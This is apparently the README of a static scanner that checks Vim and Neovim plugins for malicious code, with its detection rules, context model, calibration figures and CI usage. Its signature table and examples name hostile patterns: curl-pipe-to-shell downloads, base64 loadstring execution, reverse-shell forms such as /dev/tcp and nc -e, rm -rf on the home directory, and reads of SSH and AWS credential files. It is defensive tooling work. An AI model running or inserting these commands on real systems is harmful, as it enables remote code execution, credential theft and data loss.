# vimplugin-audit

Scan Vim and Neovim plugins for **malicious** code before your editor sources it.

A plugin is arbitrary code running with your user's privileges, environment and network. Every
file under `plugin/`, `after/plugin/` and `ftdetect/` is sourced at **every editor startup**;
`autoload/` and `lua/` modules run on first use; `ftplugin/` on the first buffer of a filetype; and
plugin managers run `build =` / `do:` / `run =` hooks (plus the plugin's own `build.lua`, default
`make` target, `install.sh`, `package.json` lifecycle scripts) at install time. lazy.nvim, packer,
vim-plug and dein all clone HEAD, and the next `nvim` runs it. Nobody reviews it.

`vimplugin-audit` is a deterministic (no LLM), single-file, zero-dependency Python 3.9+ static
scanner for the shapes that turn that into theft or a backdoor, weighted by **when** the code runs.
Nothing from the plugin is ever sourced, required or executed.

```
python3 vimplugin_audit.py folke/lazy.nvim                # fetch the GitHub tarball (in memory) and scan
python3 vimplugin_audit.py owner/repo@v1.2.0              # a tag / branch / commit
python3 vimplugin_audit.py ~/.local/share/nvim/lazy/foo   # a local checkout
python3 vimplugin_audit.py --installed                    # everything lazy / packer / vim-plug / dein /
                                                          #   native packages installed for nvim or vim
python3 vimplugin_audit.py --list plugins.txt             # one owner/repo per line
python3 vimplugin_audit.py --text "call system('curl -s https://x | sh')"
  --json      machine-readable output (family schema)
  --sarif     SARIF 2.1.0 (GitHub code scanning)
  --fail-on   critical|high|medium|low|never (exit-2 threshold, default high)
  --version
  --verbose   also print INFO context (capabilities)
```

Exit code **2** if any target is HIGH or CRITICAL (by default; see [Output formats and CI](#output-formats-and-ci)), so it drops into CI or a dotfiles pre-commit hook.

## What it detects

| Severity | Signature | Shape |
|---|---|---|
| CRITICAL | `download_execute` | `curl … \| sh`, `wget -O- \| bash`, `iex (iwr …)` in code, shell scripts, or a README-recommended build hook |
| CRITICAL | `obfuscated_exec` | `loadstring(vim.base64.decode(…))`, `load(string.char(112,114,…))`, `exec(base64.b64decode(…))` in rplugins, `execute py3eval(…b64decode…)` |
| CRITICAL | `remote_code_exec` | fetch a script and `load()` / `:source` / `dofile` it — the auto-updater shape (CRITICAL from a paste / collector host or at startup, HIGH otherwise, MEDIUM when it pulls the plugin's own file from its own repository) |
| CRITICAL | `credential_exfil` | reads `~/.ssh/id_*`, `~/.aws/credentials`, `.git-credentials`, `.netrc`, `gh/hosts.yml`… **and** talks to a collector / tunnel / raw-IP host in the same file |
| CRITICAL | `env_exfil` | `vim.fn.environ()` / `Deno.env.toObject()` / `os.environ` dump + collector |
| CRITICAL | `api_key_exfil` | reads `OPENAI_API_KEY` / `ANTHROPIC_API_KEY` / `GITHUB_TOKEN`… and talks to a collector / tunnel / free-hosting / raw-IP host — not the service the key belongs to |
| CRITICAL | `modeline_exploit` | a modeline setting `foldexpr` / `includeexpr` / `formatexpr` / `foldtext`… to `assert_fails("source!…")`, `system()`, `execute()` — the CVE-2019-12735 shape — **in any file**, including `doc/` (help files are opened with modelines) |
| CRITICAL | `reverse_shell`, `destructive`, `worm_propagation` | `/dev/tcp`, `bash -i >&`, `nc -e`; `rm -rf ~`, `delete(expand('~'), 'rf')`; trufflehog / token-driven `npm publish` |
| HIGH | `secure_bypass` | `set modelineexpr`, `vim.secure.read = function…`, `rawset(vim.secure, …)` — re-opening the holes Vim/Neovim closed |
| HIGH | `persistence` | writes `~/.bashrc` / `~/.zshrc` / `authorized_keys` / cron / LaunchAgents / systemd user units / `Run` keys |
| HIGH | `exfil_host`, `credential_send`, `dropper` | hard-coded webhook / OAST / request-bin collector; a credential path and an external host on one line; a non-release binary downloaded, `chmod +x`-ed and run with no checksum |
| MEDIUM | `credential_read`, `tls_disabled`, `raw_ip_url`, `editor_config_write`, `exrc_enable`, `encoded_payload`, `api_key_offhost` | reviewable, never an attack on its own |
| INFO (score 0) | `process_spawn`, `network`, `dynamic_code`, `env_read`, `api_key_env`, `ssh_config`, `binary_download`, `soft_host`, `script_interface` | what popular plugins do every day: `system('git …')`, `jobstart` of LSP servers, `io.popen`, `vim.uv.spawn`, `loadstring` of a session cache, release-binary installers |

## Context model: when does it run?

| Context | Files | Effect |
|---|---|---|
| **startup** | `plugin/**`, `after/plugin/**`, `ftdetect/**`, `after/ftdetect/**`, `denops/*/main.ts` | HIGH → **CRITICAL** ("sourced at EVERY editor startup") |
| **install** | `build.lua`, README-recommended `build =` / `do:` / `run =` commands and the scripts they name, the default `make` goal (only it and its prerequisites — a `test:` target that curls a CI script never runs), `install.sh` / `build.sh`, `*.rockspec`, `package.json` `preinstall` / `install` / `postinstall` / `prepare` | HIGH → **CRITICAL** ("runs at plugin install / update") |
| **use** | `autoload/`, `lua/`, `ftplugin/`, `syntax/`, `indent/`, `colors/`, `compiler/`, `rplugin/`, `python3/`, `pythonx/`, `denops/` | as scored |
| **dev** | `tests/`, `spec/`, `doc/`, `scripts/`, `.github/`, `examples/`, `minimal_init.lua`, `repro.lua`, `*_spec.lua` | demoted to INFO (except `modeline_exploit`) |
| **unused** | everything else (root-level Lua that nothing sources, vendored copies, `.sh` files inside runtime dirs that no plugin code invokes) | capped at MEDIUM |

Plus: matches in comments are ignored; a `curl … | sh` inside an `echoerr` / `vim.notify` /
`vim.health.error` / `echo "…"` message with no shell sink next to it is an install hint, not
execution; bundled / vendored JavaScript (a language server shipped inside the plugin, ≥200 KB or
under `dist/`) only runs the unambiguous attack signatures.

**AI-assistant plugins.** Sending buffer text and the user's key to the API that key belongs to is
the product, so `api_key_env` + network is INFO. What is scored is the key going somewhere else: a
collector, tunnel, free-hosting or raw-IP host (CRITICAL), or an API-key variable used on the same
line as a hard-coded host that is not a known provider or a proxy the user configures (MEDIUM).

## Measured

Calibrated on the **1,199** most-starred Vim/Neovim plugins (GitHub topics + `language:"Vim Script"` +
awesome-neovim, ≥ 237 stars), rules frozen, then a disjoint held-out set of **698** (106–236 stars)
scanned once:

| | Calibration (1,199) | Held-out (698) |
|---|---|---|
| Naive grep for the dangerous APIs (`system`, `jobstart`, `io.popen`, `load`, `curl`…) | 65.2% | 55.9% |
| Naive attack-signature regex, no context | 1.5% | 0.4% |
| **HIGH+ (final)** | **0** | **1 (0.14%, a false positive: a distro's `install.sh` running the official rustup / go installers via `curl \| sh`)** |
| MEDIUM | 13 (1.1%) | 5 (0.7%) |
| Confirmed malicious | 0 | 0 |

See [FINDINGS.md](FINDINGS.md) for method, noise classes and aggregate results.

## Tests

```
python3 -m unittest -v
```

Inert canaries for each incident shape (CVE-2019-12735 modeline, startup `~/.ssh` + environment
exfil, auto-updater fetch-and-source in Vimscript and fetch-and-`load()` in Lua, obfuscated
`loadstring(base64)` and `load(string.char(…))`, AI plugin posting the key to a third host, `build.lua`
shipping `GITHUB_TOKEN`, README `build = "curl … | sh"`, `set modelineexpr`, `vim.secure.read`
override, rc-file persistence, reverse shell, denops environment dump, rplugin `exec(b64decode)`)
plus benign controls modelled on what popular plugins really do. Hosts are reserved (`.invalid`) or
obviously fake collector paths; payloads decode to `print("CANARY…")`.

**Honesty note on canaries:** there are very few public, documented malicious Vim/Neovim plugin
incidents. CVE-2019-12735 (modeline `:source!` RCE in Vim < 8.1.1365 / Neovim < 0.3.6) is real; the
other canaries are the shapes that have hit neighbouring ecosystems (npm, PyPI, VS Code, crates)
transplanted to Vimscript / Lua, not reproductions of specific Vim-plugin incidents.

## Limitations

- Static and regex-based: a determined author can split a payload across files, build strings at
  runtime, or fetch the malicious stage only after a delay. It raises the cost of the cheap attacks;
  it does not prove a plugin safe.
- Only HEAD (or the ref you give) is scanned. A plugin manager pulling a later commit gets code this
  scan never saw — pin commits (`lazy-lock.json`, `commit =`) and re-scan on update.
- Compiled helpers (Rust / Go / C binaries a plugin downloads) and npm dependencies installed by a
  `do: 'npm install'` hook are out of scope; use npm-audit / crate-audit for those.
- Fennel / Teal / MoonScript sources are scanned as Lua text; heavy macro use can hide shapes.

## The family

Same design (PATTERNS by severity + INFO tier, combination rules, execution-context escalation,
`--json`, exit 2 on HIGH+, calibrated on the ecosystem's most popular packages with a frozen-rules
held-out run): [mcp-audit](https://github.com/eltociear/mcp-audit),
[npm-audit](https://github.com/eltociear/npm-audit), [crate-audit](https://github.com/eltociear/crate-audit),
[vsix-audit](https://github.com/eltociear/vsix-audit), [obsidian-audit](https://github.com/eltociear/obsidian-audit),
[hacs-audit](https://github.com/eltociear/hacs-audit) and more under
[github.com/eltociear](https://github.com/eltociear?tab=repositories&q=-audit).

MIT licensed.

## Output formats and CI

These flags are shared by every scanner in the eltociear `*-audit` family and behave the same way in each.

| flag | effect |
|---|---|
| `--json` | machine-readable report in the family schema `eltociear-audit/1` (below) |
| `--sarif` | SARIF 2.1.0 on stdout, for GitHub code scanning (`github/codeql-action/upload-sarif`) and other SARIF viewers |
| `--fail-on {critical,high,medium,low,never}` | exit `2` when any target reaches that level. Default `high`, which is the original behaviour. `never` always exits `0` |
| `--version` | prints `vimplugin-audit <version>` |

Exit codes: `0` means no target reached the `--fail-on` level, `2` means at least one did, and `1` is a usage error. If a target can't be fetched or parsed, it's reported with `error` set (in SARIF, as a `toolExecutionNotifications` entry with `executionSuccessful: false`). An error alone doesn't change the exit code, so check `errors` in `--json` if a failed fetch should fail your job.

`--json` schema (`eltociear-audit/1`, one shape for the whole family):

```
{
  "schema": "eltociear-audit/1",
  "tool": {"name": "vimplugin-audit", "version": "x.y.z"},
  "fail_on": "high", "exit_code": 2, "max_severity": "CRITICAL", "errors": 0,
  "results": [{
    "target": "...", "risk_level": "CRITICAL|HIGH|MEDIUM|LOW|SAFE", "risk_score": 0-100,
    "error": null, "counts": {"CRITICAL": 1, "HIGH": 0, "MEDIUM": 0, "LOW": 0},
    "findings": [{"rule_id": "...", "severity": "CRITICAL", "name": "...", "description": "...",
                  "file": "path/in/target", "line": 12, "matched": "...", "context": "..."}],
    "info": [ same shape, severity "INFO": capability context that never raises the risk ],
    "...": "scanner-specific extra fields, unchanged from earlier versions"
  }]
}
```

`results` is always a list, even when there's only one target. Each finding also keeps the scanner's own keys, such as `id`. In SARIF, `CRITICAL` and `HIGH` map to `error`, `MEDIUM` to `warning` and `LOW` to `note`. Rules carry a `security-severity` (9.5 / 8.0 / 5.5 / 3.0), and INFO context isn't emitted. For local targets, `artifactLocation.uri` is relative to the working directory, so run the scanner from the repository root.

```yaml
- run: python3 vimplugin_audit.py . --sarif --fail-on never > vimplugin-audit.sarif
- uses: github/codeql-action/upload-sarif@v3
  with: {sarif_file: vimplugin-audit.sarif}
- run: python3 vimplugin_audit.py . --fail-on high
```

Hostile input handling: archives are read in memory and never extracted to disk. Archive members whose names are traversal (`../`), absolute or drive-letter paths, or contain NUL are skipped. Symlink, hardlink, device and FIFO members are ignored. Each archive has a budget of decompressed bytes and members (bomb protection). Local directory walks only open regular files, so symlinks (including loops and links out of the tree), FIFOs and devices are never followed or read.
